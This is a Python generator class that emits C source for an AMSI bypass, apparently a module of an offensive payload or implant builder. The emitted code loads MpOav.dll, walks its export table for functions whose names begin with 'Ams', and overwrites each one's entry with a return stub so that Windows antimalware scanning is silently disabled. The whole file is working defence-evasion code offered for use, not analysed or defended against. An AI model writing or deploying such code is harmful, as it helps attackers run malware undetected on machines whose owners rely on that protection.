class _amsi_provider:
    def __init__(self):
        self.name = "amsi-provider"
        self.desc = "AMSI Bypass via MpOav.dll IAntimalwareProvider::Scan patching"

    def gen_header(self):
        return "int _patch_amsi_provider(void);"

    def gen_helpers(self):
        return """
static int _find_scan_in_vtable(void* vtable) {
    for (int i = 0; i < 20; i++) {
        void* func = *(void**)((unsigned char*)vtable + (i * 8));
        if (!func) continue;

        unsigned char* code = (unsigned char*)func;
        if (code[0] == 0x48 && code[1] == 0x89 && code[2] == 0x5C) {
            return i;
        }
    }
    return -1;
}

static void* _get_mpoav_base(void) {
    void* h = GetModuleHandleA("MpOav.dll");
    if (!h) {
        h = LoadLibraryA("MpOav.dll");
        if (!h) return 0;
    }
    return h;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _patch_amsi_provider(void) {
    void* mpoav = _get_mpoav_base();
    if (!mpoav) return 0;

    unsigned char* base = (unsigned char*)mpoav;
    unsigned short dos_sig = *(unsigned short*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (name_addr[0] == 'A' && name_addr[1] == 'm' && name_addr[2] == 's') {
            unsigned short ord = ords_ptr[i];
            void* target = (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));

            unsigned char patch[] = { 0xC2, 0x20, 0x00 };
            DWORD old;
            if (VirtualProtect(target, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
                memcpy(target, patch, sizeof(patch));
                VirtualProtect(target, sizeof(patch), old, &old);
                return 1;
            }
        }
    }

    return 0;
}

void _cleanup_amsi(void) {
}
"""
